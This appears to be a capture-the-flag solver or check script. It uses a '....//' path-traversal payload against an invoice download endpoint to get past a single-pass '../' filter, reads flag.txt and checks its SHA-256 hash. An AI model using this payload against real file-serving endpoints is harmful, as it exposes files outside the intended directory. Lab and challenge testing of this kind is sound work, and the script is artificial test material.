#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: list invoices to confirm the download endpoint is reachable
curl -sS "${BASE_URL}/api/invoices" >/dev/null

# Step 2: bypass the single-pass "../" strip with "....//" to escape the invoice directory
FLAG=$(curl -sS -G "${BASE_URL}/api/invoices/download" \
  --data-urlencode "file=....//....//flag.txt" | tr -d '\r\n')

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
